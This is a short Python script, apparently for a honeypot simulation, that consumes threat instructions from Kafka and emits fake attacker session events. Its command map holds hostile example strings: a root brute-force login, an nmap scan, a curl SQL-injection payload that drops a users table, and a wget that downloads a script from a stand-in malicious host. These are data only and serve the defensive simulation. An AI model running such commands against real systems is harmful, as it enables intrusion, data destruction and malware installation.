from kafka import KafkaConsumer, KafkaProducer
import json
import time

consumer = KafkaConsumer(
    "decision.instruction",
    bootstrap_servers="localhost:9092",
    value_deserializer=lambda m: json.loads(m.decode('utf-8')),
    group_id="honeypot-group-v2",
    auto_offset_reset='earliest'
)

producer = KafkaProducer(
    bootstrap_servers="localhost:9092",
    value_serializer=lambda v: json.dumps(v).encode('utf-8')
)

for message in consumer:
    instruction = message.value
    # Map threat types to simulated commands
    command_map = {
        "brute_force": "ssh-login --user root --pass admin123",
        "port_scan": "nmap -sS -Pn 192.168.1.1",
        "web_exploit": "curl -X POST http://internal/api --data 'id=1; DROP TABLE users'",
        "malware_distribution": "wget http://malicious-source.com/updater.sh"
    }
    
    threat_type = instruction.get("threat_type", "unknown")
    cmd = command_map.get(threat_type, "whoami")

    # simulate attacker command
    time.sleep(2)

    session_event = {
        "ip": instruction["target_ip"],
        "command": cmd,
        "threat_type": threat_type,
        "confidence": instruction.get("confidence", 0.0)
    }

    producer.send("session.event", session_event)
    print("Session event sent:", session_event)